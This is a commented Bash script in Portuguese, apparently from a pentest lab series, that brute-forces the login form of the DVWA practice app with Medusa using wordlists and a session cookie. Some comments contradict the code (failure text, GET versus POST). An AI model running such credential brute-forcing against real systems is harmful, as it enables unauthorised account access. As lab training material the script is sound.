#!/usr/bin/env bash
# ---------------------------------------------------------------
# 03 - Força bruta em formulário web (DVWA) com Medusa
#
# Formulário web é diferente de FTP/SMB: o Medusa precisa do
# módulo "web-form" e de alguns detalhes da página de login.
#
# Antes de rodar, você precisa de 2 coisas (pegue no navegador):
#   1) O cookie de sessão + o nível de segurança do DVWA
#      (DVWA > Login > F12 > Application/Storage > Cookies):
#         PHPSESSID=xxxxxxxx; security=low
#   2) Confirmar que o campo de erro é "Login failed"
#      (é a mensagem que o DVWA mostra quando a senha está errada)
#
# -m FORM:"..."        -> caminho do formulário de login
# -m DENY-SIGNAL:"..." -> texto que aparece quando o login FALHA
# -m FORM-DATA         -> como enviar os dados (POST) e os campos
# -m COOKIE            -> o cookie de sessão + security=low
#
# Uso:  ./03-brute-dvwa.sh 10.0.0.20 "PHPSESSID=abc123; security=low"
# ---------------------------------------------------------------
set -euo pipefail

ALVO="${1:-}"
COOKIE="${2:-}"
[ -z "$ALVO" ] || [ -z "$COOKIE" ] && {
  echo "Uso: $0 <IP-do-alvo> \"PHPSESSID=...; security=low\""
  exit 1
}

medusa \
  -h "$ALVO" \
  -U ../wordlists/usuarios.txt \
  -P ../wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"GET?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m COOKIE:"$COOKIE" \
  -t 4 \
  -O "medusa-dvwa-$ALVO.log"

echo
echo "[*] Dica: no DVWA 'Brute Force' o envio é GET; em outras versões pode ser POST."
echo "[*] Log salvo em medusa-dvwa-$ALVO.log"
